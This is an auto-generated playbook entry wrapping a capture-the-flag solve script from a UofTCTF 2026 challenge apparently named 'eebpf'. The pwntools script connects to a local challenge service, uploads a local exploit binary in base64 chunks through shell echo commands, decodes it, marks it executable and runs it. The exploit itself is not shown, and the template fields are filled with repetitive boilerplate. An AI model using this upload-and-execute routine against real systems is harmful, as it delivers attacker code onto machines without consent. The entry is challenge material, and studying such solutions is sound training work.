# solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3344B1CD7C4FFCA9`
> Repository: UofTCTF/uoftctf-2026-chals-public
> Original path: eebpf/solve/solve.py
> Source: https://github.com/UofTCTF/uoftctf-2026-chals-public/blob/8519e2bb29b3e49b0e48a2078728f9fc6e6cb0ac/eebpf/solve/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Uoftctf 2026 Chals Public
**Difficulty:** 

## Description

solve pow and wait for remote to boot and login ctrl-c to resume uploading exploit

## Concept

solve pow and wait for remote to boot and login ctrl-c to resume uploading exploit

## Objective

Use the documented solve script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve
- miscellaneous

## Tools

pwntools

## Phases

### analysis: Review the documented script

solve pow and wait for remote to boot and login ctrl-c to resume uploading exploit

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve

Run the documented solve script with challenge-specific values.

```python
from pwn import *
import tqdm
import base64

r = remote("localhost", 5000)
# solve pow and wait for remote to boot and login ctrl-c to resume uploading exploit
r.interactive()

dat = base64.b64encode(open("./exp", 'rb').read())

for i in tqdm.tqdm(range(0, len(dat), 0x100)):
    r.sendline(b'echo ' + dat[i:i+0x100] + b' >> exp.b64')
    r.recvuntil(b'$')

r.sendline(b'cat exp.b64 | base64 -d > exp')
r.recvuntil(b'$')
r.sendline(b'chmod +x exp')
r.recvuntil(b'$')
r.sendline(b'./exp')
r.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `UofTCTF/uoftctf-2026-chals-public`
- Path: `eebpf/solve/solve.py`
- Commit: `8519e2bb29b3e49b0e48a2078728f9fc6e6cb0ac`
- URL: https://github.com/UofTCTF/uoftctf-2026-chals-public/blob/8519e2bb29b3e49b0e48a2078728f9fc6e6cb0ac/eebpf/solve/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
